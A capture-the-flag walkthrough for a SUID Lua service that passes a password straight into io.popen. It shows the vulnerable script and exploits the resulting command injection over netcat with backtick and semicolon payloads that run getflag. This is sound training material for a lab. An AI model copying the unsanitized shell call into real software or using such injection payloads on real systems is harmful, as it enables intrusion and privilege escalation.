## 🧩 Solution

### 1️⃣ Inspect the home directory

Start by listing the files:

```bash id="l11a1"
ls -l
```

Output:

```id="l11a2"
-rwsr-sr-x 1 flag11 level11 668 Mar  5  2016 level11.lua
```

Observations:

* `level11.lua` is **owned by `flag11`**
* The **SUID bit** is set
* When executed, it runs with **`flag11` privileges**

This makes it a potential privilege escalation vector.


### 2️⃣ Analyze the Lua script

View the contents of the script:

```lua id="l11a3"
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))

function hash(pass)
    prog = io.popen("echo "..pass.." | sha1sum", "r")
    data = prog:read("*all")
    prog:close()

    data = string.sub(data, 1, 40)
    return data
end

while 1 do
    local client = server:accept()
    client:send("Password: ")
    client:settimeout(60)
    local l, err = client:receive()
    if not err then
        print("trying " .. l)
        local h = hash(l)

        if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
            client:send("Erf nope..\n");
        else
            client:send("Gz you dumb*\n")
        end
    end
    client:close()
end
```

### 🔎 Vulnerability Analysis

The critical line is:

```lua
io.popen("echo "..pass.." | sha1sum", "r")
```

What happens here:

* User input (`pass`) is directly concatenated into a shell command.
* The command is executed via `io.popen()`.
* There is **no sanitization or escaping**.

⚠️ This results in a classic **command injection vulnerability**.


### 3️⃣ Exploit the service

The script binds to `127.0.0.1:5151`. Connect using netcat:

```bash id="l11a4"
nc 127.0.0.1 5151
```

You will see:

```id="l11a5"
Password:
```

Inject a malicious payload. For example:

```bash id="l11a6"
`getflag` > /tmp/flag11
```

Or using a semicolon:

```bash id="l11a7"
foo; getflag > /tmp/flag11
```

Because the input is executed inside a shell command, `getflag` runs with **`flag11` privileges**.


### 4️⃣ Retrieve the flag

After injection, check the output file:

```bash id="l11a8"
cat /tmp/flag11
```

Output:

```id="l11a9"
Check flag. Here is your token : <flag_token>
```